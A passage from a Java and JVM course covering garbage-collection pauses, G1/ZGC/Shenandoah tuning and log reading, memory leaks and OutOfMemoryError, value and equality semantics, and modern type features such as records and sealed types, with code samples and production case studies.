The pause your users feel is **time to safepoint plus GC time**: here 3 + 12 ms. Log it with `-Xlog:safepoint`. If the GC log says 12 ms but requests froze for 400, look there, or at CPU throttling, or at the disk.

Safepoints are also used for thread dumps, heap dumps and some deoptimisations. Concurrent collectors keep the pauses short and do most work while your threads run. They need more complicated barriers for that, as the next lesson shows.

## What it changes in a design
- Latency has a tail that no code change in your handler removes. If one request calls 20 services, the chance that one of them is in a pause is high. See the lesson about the slow tail in Distributed Systems.
- Keep objects either **very short-lived or very long-lived**. A cache with a 10-minute lifetime in the heap is the worst case: everything is promoted, then dies.
- A heap that is nearly full makes the GC run all the time. Plan for live data at 30 to 50% of the heap.

```real
Where: An order service with a 2 GB heap handles 3,000 requests per second. Each request creates about 200 KB of short-lived objects, so 600 MB per second. A young collection runs about twice a second and takes 5 to 10 ms.
Problem: Pauses grew from 8 to 120 ms after the team added an in-memory cache of answers with a lifetime of five minutes. Every answer survived, was copied between the survivor spaces, moved to the old generation and died there.
Fix: Look at `Tenured` or `Old regions` in the GC log: they grew at each young GC. Move the cache to Redis, or keep the values as bytes outside the heap, or make it so small that all of it is live anyway.
Problem: A report method made 20 million small objects in a list and then sorted them. The young GC had to copy nearly everything, because everything was alive. Garbage is free, survivors are not.
Fix: Read and write the report as a stream of rows, or keep the values in primitive arrays. Then only a few objects are alive at any moment.
Story: At Twitter, an engineer searched four months for pauses of hundreds of milliseconds. The GC log showed 0.77 s of real time but only 0.37 s of CPU time. The JVM wrote its statistics to a memory-mapped file in `/tmp`, and Linux blocked the write until the disk was ready. The flag `-XX:+PerfDisableSharedMem` removes it. | https://www.evanjones.ca/jvm-mmap-pause.html
```

@@lesson The collectors: G1, ZGC and friends, logs and tuning
HotSpot has several collectors because three goals fight with each other. You can have two of them, not all three:

- **Throughput**: how much CPU time is left for your code.
- **Latency**: how long the longest pause is.
- **Footprint**: how much memory is needed on top of the live data.

| Collector | Flag | Pauses | Good for |
|---|---|---|---|
| **Serial** | `-XX:+UseSerialGC` | One thread does all the work, everything stops | Heaps up to about 100 MB, one CPU, small tools |
| **Parallel** | `-XX:+UseParallelGC` | Many threads, everything stops. Long full collections | Batch jobs where only the total time counts |
| **G1** | default. Up to Java 26, Serial below 2 CPUs or 1,792 MB | Many short pauses with a goal of 200 ms | Most services, heaps of some GB |
| **ZGC** | `-XX:+UseZGC` | Usually below 1 ms, for any heap size up to 16 TB | Latency goals, large heaps |
| **Shenandoah** | `-XX:+UseShenandoahGC` | Around 1 to 10 ms | Similar goals. Not in Oracle's builds, but in many others |
| Epsilon | experimental | Never collects | Tests and very short programs |

CMS, which old books praise, was removed in Java 14.

The program of the last lesson (3 GB allocated, 40 MB alive, 512 MB heap) with each collector, JDK 25 on a 12-thread laptop:

| | Number of pauses | Longest | All pauses together | Whole run |
|---|---|---|---|---|
| Serial | 21 | 22.3 ms | 347 ms | 1.20 s |
| Parallel | 29 | 12.0 ms | 200 ms | 1.04 s |
| G1 | 11 | 16.1 ms | 139 ms | 1.15 s |
| Shenandoah | 56 | 1.1 ms | 22 ms | 1.13 s |
| ZGC | 74 | 0.4 ms | 2.3 ms | 1.12 s |

One short run is not a benchmark, but the shape is typical. ZGC did not work less. It worked **while** the program ran, on other cores. In a pod with one CPU, that work would come out of your requests.

## G1: many regions instead of two blocks
**G1** (Garbage First) cuts the heap into about 2,048 equal **regions**. The JVM chooses 1 to 32 MB for each, and the flag allows up to 512 MB. Each region has a role that can change.

```cells
Heap: Eden, Eden, Old, *Survivor, free, Old, Eden, Humongous, Humongous, free, Old, free
```

- With an 8 GB heap, a region is 8,192 / 2,048 = 4 MB.
- An object of **half a region or more** is **humongous**. It gets its own regions in the old generation, and the rest of its last region is wasted. A 2.1 MB array in a 4 MB region wastes 1.9 MB.
- G1 chooses the number of Eden regions so that one collection fits its pause goal, `-XX:MaxGCPauseMillis=200`.
- Each region (or group of regions) has a **remembered set**: which cards elsewhere point into it. So G1 can collect *some* old regions without searching the whole heap. "Garbage First" means it takes the regions with the most garbage first.

The cycle:

```flow
Young collections > old part fills to a threshold (starts at 45%) > concurrent marking > Remark and Cleanup, short pauses > mixed collections
```

A **mixed** collection takes all young regions plus some old ones. G1 spreads the old ones over about 8 collections. From a real log (JDK 25, heap made small with `-Xmx160m`):

```
GC(18) Pause Young (Concurrent Start) (G1 Evacuation Pause) 143M->87M(160M) 4.285ms
GC(19) Concurrent Mark Cycle
GC(19) Pause Remark 104M->62M(160M) 0.625ms
GC(19) Pause Cleanup 66M->66M(160M) 0.040ms
GC(19) Concurrent Mark Cycle 7.716ms
GC(20) Pause Young (Prepare Mixed) (G1 Evacuation Pause) 102M->51M(160M) 3.488ms
GC(21) Pause Young (Mixed) (G1 Evacuation Pause) 138M->58M(160M) 5.718ms
```

Remark freed 42 MB at once, because some regions held only dead objects.

**The bad path.** If there is no free region to copy to, the log shows `Evacuation Failure`. If marking does not finish in time, G1 does a **Full GC**, `Pause Full`, which stops everything and compacts the whole heap. On a large heap this takes seconds. A healthy G1 service has none.

## ZGC and Shenandoah: moving objects while you run
Copying objects is hard when threads use them. Both collectors solve it with a **barrier on reading**.

ZGC stores state bits inside each reference: a **coloured pointer**. When your code loads a reference from a field, a few instructions check the colour:

1. Colour is good: continue. This is the normal case.
2. Colour is bad: the object has moved or was not checked in this phase. The thread looks up the new address, or helps to move the object.
3. The thread repairs the field, so the next read takes the fast path.

```timeline
unit ms
Your threads: 0-100 run all the time
Pauses: 10-11! mark start; 50-51! mark end; 60-61! relocate start
ZGC threads: 11-50 mark; 61-95 move objects
```

The pauses are drawn too large here. In the run above, they took 0.01 to 0.4 ms, because they do not depend on the heap size. The price is a slower read of references, no compressed references, and CPU for the GC threads.

If you allocate faster than ZGC can free, your thread must wait: an **allocation stall**. Then you need more heap or more CPU, not another flag.

| Version | ZGC | Shenandoah |
|---|---|---|
| 15 | Ready for production | Ready for production |
| 21 | Generational mode available, needs `-XX:+ZGenerational` | |
| 23, 24 | Generational by default, then the old mode removed | Generational mode, experimental in 24 |
| 25 | Only generational | Generational mode supported |
| 28 (planned for March 2027) | | Generational by default |

Generational mode matters: without it, the collector had to mark the whole heap to find the many young dead objects.

## Reading a G1 log line by line
Always switch the log on in production. It costs almost nothing:

```bash
java -Xlog:gc*,safepoint:file=gc.log:time,uptime:filecount=5,filesize=20m -jar app.jar
```

One real young collection (JDK 25, 512 MB heap, so 1 MB regions):

```
[0.750s] GC(6) Pause Young (Normal) (G1 Evacuation Pause)
[0.750s] GC(6) Using 10 workers of 10 for evacuation
[0.761s] GC(6)   Pre Evacuate Collection Set: 0.17ms
[0.761s] GC(6)   Merge Heap Roots: 0.08ms
[0.761s] GC(6)   Evacuate Collection Set: 9.54ms
[0.761s] GC(6)   Post Evacuate Collection Set: 0.48ms
[0.761s] GC(6) Eden regions: 277->0(277)
[0.761s] GC(6) Survivor regions: 30->30(39)
[0.761s] GC(6) Old regions: 51->63
[0.761s] GC(6) Humongous regions: 0->0
[0.761s] GC(6) Pause Young (Normal) (G1 Evacuation Pause) 356M->91M(512M) 11.409ms
[0.761s] GC(6) User=0.03s Sys=0.08s Real=0.01s
```

| Line | What it tells you |
|---|---|
| `GC(6)` | Number of the collection. Lines with the same number belong together |
| `Normal`, `G1 Evacuation Pause` | Type and reason: Eden was full. Watch for `Mixed`, `Concurrent Start`, `Humongous Allocation` |
| `10 workers` | On 12 threads: 8 + 5/8 of the other 4, rounded down |
| `Merge Heap Roots` | Work for the remembered sets. Large when many old objects were changed |
| `Evacuate Collection Set` | The copying. 9.5 of 11.4 ms, so the pause depends on survivors |
| `Eden 277->0(277)` | 277 regions were full, and the next Eden may again use 277 |
| `Old 51->63` | 12 MB were promoted |
| `356M->91M(512M) 11.409ms` | Used before, used after, heap size, pause |
| `User, Sys, Real` | CPU time of all GC threads, kernel time, clock time |

Two numbers to calculate. The collection before ended at 0.687 s.

```
Allocation rate = 277 MB / 0.074 s = about 3.7 GB per second
Promotion rate  = 12 MB / 0.074 s  = about 160 MB per second
```

The first number says how often you collect. The second says how soon the old generation is full. If `Real` is far larger than `User` + `Sys`, the threads had no CPU: look at throttling or a busy host.

## Tuning in the right order
1. **Decide the goal** in numbers: p99 below 50 ms, or a batch in one hour.
2. **Update Java.** Newer collectors improve more than flags do. Java 26, for example, made the G1 write barrier much shorter, and the JEP reports 5 to 15% more throughput for programs that change many references.
3. **Set the heap.** Measure the live data after a full or mixed collection and give 2 to 3 times as much. Set `-Xms` equal to `-Xmx` for servers.
4. **Reduce allocation.** Use a profiler (the lesson about diagnosis). This is worth more than any flag.
5. **Choose the collector** by the goal.
6. Only then change one flag, measure, and keep it only if it helps. Do not set `-Xmn` with G1. It takes away the freedom to meet the pause goal.

Each step of `-XX:MaxGCPauseMillis` downwards means a smaller Eden, more collections and more promotion. 200 to 50 can help. 200 to 5 makes everything worse.

**Go** has a concurrent collector that does not move objects and is not generational. It has few settings, `GOGC` and `GOMEMLIMIT`. **C++** and Rust have no pauses and no collector, and you pay with design work or, in C++, with bugs. **Python** frees most objects at once by counting.

**For system design:** say "p99 of 20 ms with a 64 GB heap: ZGC", or "nightly job: Parallel", or "small service: G1 and default flags". And remember that five heaps of 4 GB are often easier than one of 20.

```real
Where: A search service with 16 GB heap, G1, and a promise of 100 ms for 99.9% of requests. The heap holds a large index, and each request makes many small objects.
Problem: Once an hour, a pause of 2 to 4 s appeared. The log said `Pause Full (G1 Compaction Pause)`, and before it `Humongous regions: 610->640`. The service read documents into `byte[]` of 5 MB, and with 8 MB regions each of them was humongous.
Fix: Read in chunks of 64 KB and reuse the buffers. If you cannot change the code, set `-XX:G1HeapRegionSize=16m`, so 5 MB is below half a region.
Problem: A team set `MaxGCPauseMillis` to 10 to be faster. G1 shrank Eden, collected 8 times a second, and objects had no time to die. CPU use rose by a third and p99 did not move.
Fix: Go back to the default and test ZGC with the same traffic. It trades some CPU for pauses that you cannot see in the p99.
Story: Netflix switched its default from G1 to Generational ZGC on JDK 21 and later. In March 2024, more than half of its critical streaming services ran that way. | https://inside.java/2024/03/06/generational-zgc-netflix
```

@@lesson Memory leaks, reference types and OutOfMemoryError
The garbage collector frees what is **unreachable**. It cannot know what you **no longer need**. A Java memory leak is an object that a root still reaches although nobody will use it again.

```graph
node Static map 0 0
node HashMap 1 0
node Session of Asha 2 0 bad
node 40 MB report 3 0 bad
Static map -> HashMap: root
HashMap -> Session of Asha: never removed
Session of Asha -> 40 MB report
```

One forgotten entry can hold a large tree of objects.

## How it looks from outside
The heap graph always goes up and down. Look at the **lowest point after each full or mixed collection**.

```bars
After GC, 10:00: 400 MB
After GC, 12:00: 640 MB
After GC, 14:00: 880 MB
After GC, 16:00: 1120 MB
```

A straight line up is a leak: here 120 MB per hour. With a 2 GB heap it ends less than eight hours later. Before the end, the GC runs more and more often, CPU goes to 100%, and the service gets slow long before the error appears.

## The usual suspects
| Leak | Why it stays | Fix |
|---|---|---|
| **Static map as a cache** | Static field is a root, nothing is ever removed | A cache with a size limit and expiry, such as Caffeine |
| **Listeners and callbacks** | The long-lived sender holds each receiver | Remove in `close()`, or keep weak references |
| **`ThreadLocal` in a pool** | The thread lives for ever, so its map does too | `remove()` in `finally`, or a scoped value |
| **Class loader** | One object of an old deployment keeps its class, which keeps the loader, which keeps **all** classes | Stop threads, timers and drivers when the app is undeployed |
| **Unclosed resources** | Streams, connections and `Stream`s from `Files.lines` hold native memory or handles | `try`-with-resources |
| **Inner class** | A non-static inner object holds its outer object | `static` nested class |
| **Unlimited queue** | Work arrives faster than it is done | A bounded queue that rejects |
| **Bad key** | `equals`/`hashCode` missing or changing, so entries are never found or replaced | Immutable keys, such as records |

The `ThreadLocal` case in detail, because it is asked often. Each thread has a small map. The key is the `ThreadLocal`, held weakly. The **value is held strongly**:

```tree
Pool thread | GC root, alive for weeks
  ThreadLocalMap
    Entry
      key: ThreadLocal | weak reference
      value: user context of request 17 | strong, stays until remove() or overwrite
```

There are two bugs in one: memory, and **data of one user in the request of the next**. The second is a security problem.

```java
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class Context {
    private static final ThreadLocal<String> USER = new ThreadLocal<>();

    static void handle(String user, boolean cleanUp) {
        try {
            if (user != null) USER.set(user);
            System.out.println("request of " + user + " sees user " + USER.get());
        } finally {
            if (cleanUp) USER.remove();
        }
    }

    public static void main(String[] args) {
        try (ExecutorService pool = Executors.newFixedThreadPool(1)) {
            pool.execute(() -> handle("asha", false));   // forgot remove()
            pool.execute(() -> handle(null, true));      // anonymous request on the same thread
            pool.execute(() -> handle(null, true));
        }
    }
}
```

```
request of asha sees user asha
request of null sees user asha
request of null sees user null
```

## Four strengths of reference
| Type | Collected when | `get()` | Use |
|---|---|---|---|
| **Strong** (normal) | Never, while reachable | | Everything |
| **Soft** | Memory is short, always before an `OutOfMemoryError` | Object or `null` | Rarely a good idea: it fills the heap first and makes the GC work hard |
| **Weak** | At the next collection that sees it without strong references | Object or `null` | Extra data for an object: `WeakHashMap`, listeners |
| **Phantom** | After collection, only as a message in a queue | Always `null` | Freeing native memory. Use `java.lang.ref.Cleaner` |

`WeakHashMap` has weak **keys**, but strong values. If the value refers to its own key, nothing is ever removed. And a `String` literal as key is never collected. Finalizers (`finalize()`) are deprecated for removal. They run late or never.

## The messages of OutOfMemoryError
| Message | What is full | First step |
|---|---|---|
| `Java heap space` | Heap | Heap dump |
| `GC overhead limit exceeded` | Heap, nearly: about 98% of the time in GC, less than 2% freed, five times in a row. Thrown by Parallel, and by G1 only since Java 26 | The same as above |
| `Metaspace` | Class data, if limited | Class loader leak, or code that generates classes without end |
| `Cannot reserve ... bytes of direct buffer memory` | Direct memory | Buffers not released. Compare with `-XX:MaxDirectMemorySize` |
| `Requested array size exceeds VM limit` | Nothing. The array is too long | A wrong size, often from an overflow |
| `unable to create native thread` | OS limit of threads or processes, or native memory | Count the threads. The heap is not the problem |

An `OutOfMemoryError` hits the thread that asks **next**. It is often innocent. The stack trace shows the last drop, not the leak. After it, other threads may be in a broken state, so let the process die and be restarted:

```bash
java -XX:+HeapDumpOnOutOfMemoryError -XX:HeapDumpPath=/dumps \
     -XX:+ExitOnOutOfMemoryError -jar app.jar
```

Give `/dumps` its own volume. A dump is as large as the live heap, and it contains customer data in clear text. Protect it like a database copy.

## Finding a leak, step by step
**1. A histogram.** It needs no large file, but it runs a full GC first, so expect a pause:

```bash
jcmd <pid> GC.class_histogram | head
```

Real output for a program with 40,000 sessions in a static map (JDK 25, module names removed):

```
 num     #instances         #bytes  class name
   1:        129104       43598352  [B
   2:         89020        2136480  java.lang.String
   3:         41144        1316608  java.util.HashMap$Node
   4:         40000         960000  Leak$Session
```

`[B` means `byte[]`. It is nearly always the first line and says nothing. **Look for the first class of your own**: 40,000 `Session` objects. Are 40,000 users online? Take a second histogram ten minutes later and compare.

**2. A heap dump.** `jcmd <pid> GC.heap_dump /dumps/a.hprof`. The JVM stops while it writes, roughly seconds per GB. Take the pod out of the load balancer first.

**3. Open it** in Eclipse MAT or VisualVM. Two sizes are shown:

- **Shallow size**: the object alone. A `HashMap` has 48 bytes.
- **Retained size**: everything that would be freed with it. The same map may retain 1.2 GB.

Sort by retained size. The **dominator tree** shows which object keeps the memory. Then ask for the **path to GC roots**, without weak references. It reads like this: `static Leak.SESSIONS -> HashMap -> table -> Node -> Session -> byte[]`. The first names in this path are the bug.

**For system design:** every in-memory structure in your drawing needs an answer to "what limits it?". A size, a lifetime, or a queue that rejects. "It will not get that big" is not an answer.

**C and C++** leak when nobody calls `free` and the pointer is lost. Java leaks when somebody still *has* the pointer. Python has both kinds of trouble rarely, but the same static dictionary leaks there too.

```real
Where: A travel site keeps a search session in memory per visitor, with the last results, so that "sort by price" needs no new search.
Problem: After a marketing campaign, each pod restarted every three hours. The sessions had no end: a visitor who closed the browser stayed in the map for ever, with 300 KB of results.
Fix: Use Caffeine with `maximumSize` and `expireAfterAccess(20 min)`, and publish size and evictions as metrics. Later, move the sessions to Redis, so that a restart does not lose them.
Problem: A customer saw another customer's name in the page header. A filter wrote the user into a `ThreadLocal`, and one error path returned before the cleanup. The next request on that thread had no login and showed the old name.
Fix: Set and remove in one place, a filter with `try` and `finally`. Add a test that sends two requests over a pool with exactly one thread.
Problem: Pods died with `unable to create native thread`, and the team doubled the heap. It happened sooner, because a larger heap leaves less memory for stacks. The code called `Executors.newFixedThreadPool` inside a request and never closed it.
Fix: `jcmd <pid> Thread.print` showed 9,000 threads named `pool-812-thread-1` and similar. Create one pool at the start of the program and give its threads a clear name.
```

@@lesson Values, objects, strings and the equals contract
Java has two kinds of values: eight **primitives**, which are the value itself, and **references**, which point to an object. Most surprises in this lesson come from mixing them up.

## Primitives and wrappers
| Primitive | Bytes | Wrapper object | Cost of the wrapper |
|---|---|---|---|
| `byte`, `boolean` | 1 | `Byte`, `Boolean` | All values are cached |
| `short`, `char` | 2 | `Short`, `Character` | 16 bytes, small values cached |
| `int`, `float` | 4 | `Integer`, `Float` | 16 bytes |
| `long`, `double` | 8 | `Long`, `Double` | 24 bytes (16 with compact headers) |

**Autoboxing** is a compiler trick: `Integer x = 5` becomes `Integer.valueOf(5)`, and `int y = x` becomes `x.intValue()`. If `x` is `null`, the second one throws a `NullPointerException` on a line where nobody sees a method call.

**The Integer cache.** `valueOf` returns shared objects for **-128 to 127**. Outside, it normally makes a new object each time. So `==`, which compares references, seems to work in tests with small numbers and fails in production with real IDs:

```java
import java.util.HashSet;
import java.util.Objects;
import java.util.Set;

public class Values {
    static final class Seat {
        int row;
        Seat(int row) { this.row = row; }
        @Override public boolean equals(Object o) { return o instanceof Seat s && s.row == row; }
        @Override public int hashCode() { return Objects.hash(row); }
    }

    static void change(StringBuilder text, int number) {
        text.append("!");                    // changes the caller's object
        text = new StringBuilder("other");   // changes only this local variable
        number = 99;                         // the same
    }

    public static void main(String[] args) {
        Integer a = 127, b = 127, c = 1000, d = 1000;
        System.out.println("1. " + (a == b) + " " + (c == d) + " " + c.equals(d));

        String s1 = "tea", s2 = "tea", s3 = new String("tea");
        System.out.println("2. " + (s1 == s2) + " " + (s1 == s3) + " " + (s1 == s3.intern()));

        StringBuilder text = new StringBuilder("hello");
        int number = 1;
        change(text, number);
        System.out.println("3. " + text + " " + number);

        Set<Seat> seats = new HashSet<>();
        Seat seat = new Seat(1);
        seats.add(seat);
        seat.row = 2;                        // the key changes while it is in the set
        System.out.println("4. " + seats.contains(seat) + " " + seats.size());

        System.out.println("5. " + (0.1 + 0.2) + " " + (Integer.MAX_VALUE + 1) + " " + (char) ('a' + 1));
    }
}
```

```
1. true false true
2. true false true
3. hello! 1
4. false 1
5. 0.30000000000000004 -2147483648 b
```

Rules: compare wrappers with `equals`, use `BigDecimal` or a `long` in cents for money, and `Math.addExact` when an overflow must not pass silently.

**The cost of boxing.** `Long sum = 0L; for (...) sum += x;` creates a new object in each turn. Adding 100 million numbers took about 33 ms with `long` and 340 ms with `Long` here (JDK 25, laptop, after warm-up). Use `long`, `IntStream`, `LongStream` and arrays in hot code.

## Pass by value, always
Java copies the argument. For an object, the thing that is copied is the **reference**. So the method can change the object, but cannot make the caller's variable point to another one. Line 3 of the output shows both.

```cells
Caller: *text = address 500, number = 1
Method change, own copies: *text = address 500, number = 1
After text = new StringBuilder: caller text = 500, method text = 720
```

**C++** can pass a real reference (`int&`), and then an assignment inside the function changes the caller's variable. **Python** works like Java.

## Strings from the inside
```tree
String object, 24 bytes
  value: byte[] | the characters
  coder: byte | 0 = Latin-1 with 1 byte each, 1 = UTF-16 with 2 or 4 bytes
  hash: int | calculated at the first hashCode(), then kept
```

- **Compact strings** (Java 9): if every character fits in Latin-1, one byte each is enough. `café` takes 4 bytes. One character such as `₹` changes the whole string to 2 bytes per character: `₹100` takes 8.
- **Immutable**: no method changes a string, and each change gives a new one. Four reasons: the hash can be kept, literals can be shared, many threads can use it without locks, and a checked file name or user name cannot change after the check.
- **String pool**: a table inside the JVM with one copy of each literal. `"tea" == "tea"` is true because both point to the pool. `new String("tea")` makes another object. `intern()` returns the pooled one. The pool is in the heap, and unused entries are collected.

**Building strings.** `a + b + c` in one expression is fine. Since Java 9, `invokedynamic` creates one exact-size result. The problem is a loop:

```java
public class Concat {
    public static void main(String[] args) {
        int n = 100_000;
        long t = System.nanoTime();
        String s = "";
        for (int i = 0; i < n; i++) s += "x";             // copies everything each time
        long t2 = System.nanoTime();
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < n; i++) sb.append("x");       // copies only when the array grows
        long t3 = System.nanoTime();
        System.out.println(s.length() == sb.length());
        System.out.println("+=            " + (t2 - t) / 1_000_000.0 + " ms");
        System.out.println("StringBuilder " + (t3 - t2) / 1_000_000.0 + " ms");
    }
}
```

JDK 25 on a laptop: 855 ms with `+=` and 5 ms with `StringBuilder`, for the same 100,000 characters.

By hand: turn number i copies i characters, so 100,000 turns copy 100,000² / 2 = 5 billion bytes. `StringBuffer` is an old `StringBuilder` with `synchronized` on each method. You do not need it.

## equals and hashCode
The contract:

1. `equals` is reflexive, symmetric, transitive, and `x.equals(null)` is false.
2. If two objects are equal, they **must** have the same `hashCode`.
3. The other way round is allowed: different objects may share a hash code. That is a collision.

Why the second rule? A `HashMap` uses the hash code to choose the bucket and only then calls `equals` inside this bucket.

| You write | What happens |
|---|---|
| Neither | Identity: two equal orders are two different keys |
| Only `equals` | Two equal objects go to different buckets. The set contains both, and `get` finds nothing |
| Only `hashCode` | Same bucket, but `equals` says no. Still duplicates |
| Both, on a field that changes | Line 4 of the output: the set holds the object and says it does not |
| Both, on fixed fields, or a **record** | Correct |

`String.hashCode` is `31 * h + next character`. So `"Aa"` gives 65 × 31 + 97 = 2,112 and `"BB"` gives 66 × 31 + 66 = 2,112. An attacker can build thousands of such keys; the lesson about `HashMap` shows the defence. `BigDecimal` has a trap of its own: `2.0` and `2.00` are not `equals`, but `compareTo` says 0.

## final and static
| Word | On | Meaning |
|---|---|---|
| `final` | Variable, field | Assigned once. The **object** behind it can still change: `final List` can grow |
| `final` | Method, class | Cannot be overridden or extended |
| `static` | Field | One per class (and class loader), not per object. It is a GC root |
| `static` | Method | No `this`. Chosen at compile time, so it is hidden, not overridden |
| `static final` | Primitive or String constant | Copied into the classes that use it. After a change, recompile them all |

`final` fields have a second job: a promise between threads. The lesson about the memory model explains it. `finally` is a block that runs after `try` in every normal case (not after `System.exit` or a killed process), and `finalize` is a dead method. The three have only their first letters in common.

```real
Where: A cinema booking backend. Seats, users and orders have `Long` IDs, and a set of seat objects is used to find double bookings.
Problem: The check `if (order.getUserId() == user.getId())` worked for all test users and for the first 127 customers. Then customers could not open their own orders.
Fix: `Objects.equals(a, b)`, which also handles `null`. Switch on the static check for this (Error Prone calls it `BoxedPrimitiveEquality`), because reviewers do not see it.
Problem: Two workers confirmed the same seat. The duplicate check used a `HashSet<Seat>`, but `hashCode` included the status, and the status changed from HELD to PAID while the seat was in the set.
Fix: Build equality only from what identifies the thing (show ID and seat number) in a record `SeatKey`. The state belongs in the map value. The final protection is a unique constraint in the database.
```

@@lesson Types in modern Java: generics, records, sealed, patterns, exceptions
Types are how you make wrong programs impossible to compile. This lesson shows what the compiler does for each feature, because interviewers ask about the limits, and the limits come from the mechanism.

## Interface or abstract class?
| | Interface | Abstract class |
|---|---|---|
| Fields | Only `static final` constants | Any state |
| Constructor | No | Yes |
| Methods with a body | `default`, `static`, `private` | Any |
| How many per class | Many | One |
| Use it to say | "can do this": `Comparable`, `PaymentGateway` | "is a kind of", with shared state and steps |

Start with an interface. Use an abstract class only when the subclasses share **fields**. `default` methods exist so that an old interface can grow: `List.sort` came in Java 8 without breaking old classes. If a class inherits the same default from two interfaces, it does not compile until the class overrides it.

## Nested classes
| Kind | Holds the outer object? | Typical use |
|---|---|---|
| `static` nested | No | Builder, node of a list. **The default choice** |
| Inner (non-static) | It can: hidden field `this$0` | An iterator that needs the collection |
| Anonymous | Can, plus copied local variables | Mostly replaced by lambdas |
| Lambda | Only if it uses `this` or a field | Callbacks |

A captured local variable must be **effectively final**, because the class gets a *copy*. Two different values of "the same" variable would be confusing.

## Generics are erased
`List<String>` exists for the compiler. In the class file it is a plain `List`, and the compiler adds casts where you read. This is **type erasure**. It was chosen in Java 5 so that old and new code could work together.

```flow
You write: String s = names.get(0) > javac checks the types > bytecode: names.get(0) returns Object > checkcast String > s
```

What follows from it:

- `new T()`, `new T[10]` and `x instanceof List<String>` (from an `Object`) do not compile. The type is not known at run time.
- `List<String>` and `List<Integer>` have the same class object. Two overloads that differ only in that do not compile.
- `List<int>` is not possible, so numbers are boxed.
- With raw types or unchecked casts, a wrong object can enter a list. The `ClassCastException` comes later, at a line without any visible cast. This is **heap pollution**. Never ignore an "unchecked" warning.

**C++** templates are the opposite: the compiler creates separate code for each type. `vector<int>` holds plain numbers, and the price is longer builds and larger programs.

### Wildcards: PECS
`List<Integer>` is **not** a `List<Number>`. Otherwise you could add a `Double` to a list of integers. A wildcard loosens this in one direction:

```cells
List of ? extends Number: you may READ Number, you may add nothing
List of ? super Integer: you may ADD Integer, you read only Object
```

**P**roducer **E**xtends, **C**onsumer **S**uper: if the parameter gives you values, use `extends`. If it takes values, use `super`.

```java
import java.util.ArrayList;
import java.util.List;

public class Pecs {
    static <T> void copy(List<? extends T> from, List<? super T> to) {
        for (T item : from) to.add(item);
    }

    static double sum(List<? extends Number> values) {
        double total = 0;
        for (Number n : values) total += n.doubleValue();
        return total;
    }

    public static void main(String[] args) {
        List<Integer> ints = List.of(1, 2, 3);
        List<Number> numbers = new ArrayList<>(List.of(0.5));
        copy(ints, numbers);
        System.out.println(numbers + " " + sum(numbers));
        System.out.println(new ArrayList<String>().getClass() == new ArrayList<Integer>().getClass());
    }
}
```

It prints `[0.5, 1, 2, 3] 6.5` and `true`.

## Records, sealed types and patterns
| Feature | Final since | What it does |
|---|---|---|
| `record` | 16 | Class with final fields. The compiler writes constructor, accessors, `equals`, `hashCode` and `toString` |
| `instanceof` with a variable | 16 | Test and cast in one step |
| `sealed` | 17 | Only the named classes may implement the type |
| Patterns in `switch`, record patterns | 21 | Choose by type and take the object apart |
| `_` for unused names | 22 | `case Declined(_)` |

Together they describe "one of these cases, each with its own data", and **the compiler proves that you handled all of them**:

```java
import java.util.List;

public class Payments {
    sealed interface Result permits Paid, Declined, Unknown {}
    record Paid(String id, long cents) implements Result {
        Paid {                                              // compact constructor: checks before the fields are set
            if (cents <= 0) throw new IllegalArgumentException("cents must be positive: " + cents);
        }
    }
    record Declined(String reason) implements Result {}
    record Unknown(String id) implements Result {}

    static String next(Result r) {
        return switch (r) {                                 // no default on purpose
            case Paid(var id, var cents) when cents > 100_000 -> "review " + id;
            case Paid(var id, _) -> "ship " + id;
            case Declined(var reason) -> "tell the customer: " + reason;
            case Unknown(var id) -> "ask the provider about " + id;
        };
    }

    public static void main(String[] args) {
        for (Result r : List.of(new Paid("p1", 4_999), new Paid("p2", 250_000), new Declined("no funds"), new Unknown("p4"))) {
            System.out.println(next(r));
        }
    }
}
```

```
ship p1
review p2
tell the customer: no funds
ask the provider about p4
```

If a colleague adds `record Refunded(...)`, this `switch` no longer compiles. That is the point of leaving `default` out. A record is only *shallowly* immutable: a `List` inside it can still change, so write `items = List.copyOf(items);` in the compact constructor. JPA entities cannot be records, because JPA needs a constructor without arguments and fields it can set.

**Enums** are classes with a fixed number of instances. Each constant can have fields and its own method body. Use `EnumMap` and `EnumSet`: they are an array and a bit set inside. Never store `ordinal()` in a database, because a new constant in the middle shifts all numbers.

## Exceptions
```tree
Throwable
  Error | the JVM is in trouble: OutOfMemoryError, StackOverflowError. Do not catch and continue
  Exception | checked: the compiler forces you to catch or declare. IOException, SQLException
    RuntimeException | unchecked: usually a bug or a broken rule. NullPointerException, IllegalStateException
```

Use a checked exception only if the direct caller can do something useful. Spring and most new libraries use unchecked ones, because checked ones do not pass through lambdas and make people write empty `catch` blocks.

**What an exception costs.** Creating it walks the whole stack to record the trace. Measured with JDK 25 on a laptop: about 0.5 microseconds at a shallow depth and 4 microseconds below 100 frames, against about one nanosecond for a normal return. So use it for the unusual, not for "user not found" in a hot loop.

**The vanished stack trace.** When C2 sees the same `NullPointerException` thrown very often at one place, it starts to throw a ready-made object **without trace and message**. In a test on JDK 25 this began after 5,126 exceptions. The log then has only `java.lang.NullPointerException`. Search the log from earlier, or start with `-XX:-OmitStackTraceInFastThrow`. Since Java 15 the message also names what was null (Java 14 needed a flag for it).

Rules for production:

- `throw new OrderException("order " + id, e)`: always pass the **cause**.
- Log **or** rethrow, not both. Otherwise one failure appears five times.
- `try (var in = Files.newInputStream(p))` closes in the reverse order, even after an exception. A second exception from `close()` is added as "suppressed" and does not hide the first.
- `return` inside `finally` throws the exception away. Do not do it.
- After `catch (InterruptedException e)`, call `Thread.currentThread().interrupt()` or rethrow. If not, the pool cannot stop the thread.

## Optional
`Optional` says in the type that a result can be missing. Use it as a **return type**. Do not use it for fields, parameters or in collections, where it costs an extra object of 16 bytes and helps nobody. `orElse(loadDefault())` always runs `loadDefault`, even when a value is there. `orElseGet(() -> loadDefault())` runs it only when needed.

**For system design:** the LLD round is where this pays off. A sealed `Result` instead of a `boolean` shows that you thought about the third case: the payment whose result you do not know. **Python** has `match` and type hints, but only an extra tool checks them. **C++** has `std::variant` with `visit`.

```real
Where: A payment service that calls three providers. Each call can end in success, in refusal, or in a timeout that says nothing about the money.
Problem: The method returned `true` or `false`. A timeout became `false`, the shop asked for another card, and some customers paid twice.
Fix: A sealed type with three cases, `Paid`, `Declined` and `Unknown`. The compiler forced every caller to handle the third one: ask the provider with the same idempotency key.
Problem: Two nightly jobs logged only the line `java.lang.NullPointerException`, thousands of times, without a line number. The team could not find the place.
